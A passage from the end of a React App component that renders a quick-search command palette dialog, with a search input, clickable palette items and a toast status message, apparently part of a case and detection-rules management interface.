        <div className="dialog-head">
          <div style={{ display: 'flex', alignItems: 'center', gap: 8, flex: 1 }}>
            <Search size={16} color="var(--muted)" />
            <input
              type="search"
              value={paletteQuery}
              onChange={(e) => setPaletteQuery(e.target.value)}
              placeholder="Jump to a case, step, report, or detection rules…"
              aria-label="Quick search input"
              style={{
                flex: 1,
                border: 'none',
                outline: 'none',
                background: 'transparent',
                color: 'var(--text)',
                font: 'inherit',
                fontSize: '0.92rem',
              }}
            />
          </div>
          <button
            type="button"
            className="btn"
            aria-label="Close quick search"
            onClick={() => setPaletteOpen(false)}
          >
            <X size={14} />
          </button>
        </div>
        <div style={{ padding: 10, maxHeight: 300, overflowY: 'auto' }}>
          {paletteItems.map((item) => (
            <button
              key={item.id}
              type="button"
              onClick={() => {
                void item.run();
                setPaletteOpen(false);
              }}
              style={{
                width: '100%',
                textAlign: 'start',
                border: 'none',
                background: 'transparent',
                padding: '9px 12px',
                borderRadius: 10,
                color: 'inherit',
                font: 'inherit',
                cursor: 'pointer',
                display: 'flex',
                alignItems: 'center',
                gap: 10,
              }}
            >
              <span className="pill">{item.group}</span>
              <span style={{ fontWeight: 600 }}>{item.label}</span>
            </button>
          ))}
        </div>
      </dialog>

      {toast && (
        <div role="status" aria-live="polite" className="cb-toast">
          {toast}
        </div>
      )}
    </>
  );
}

export default App;
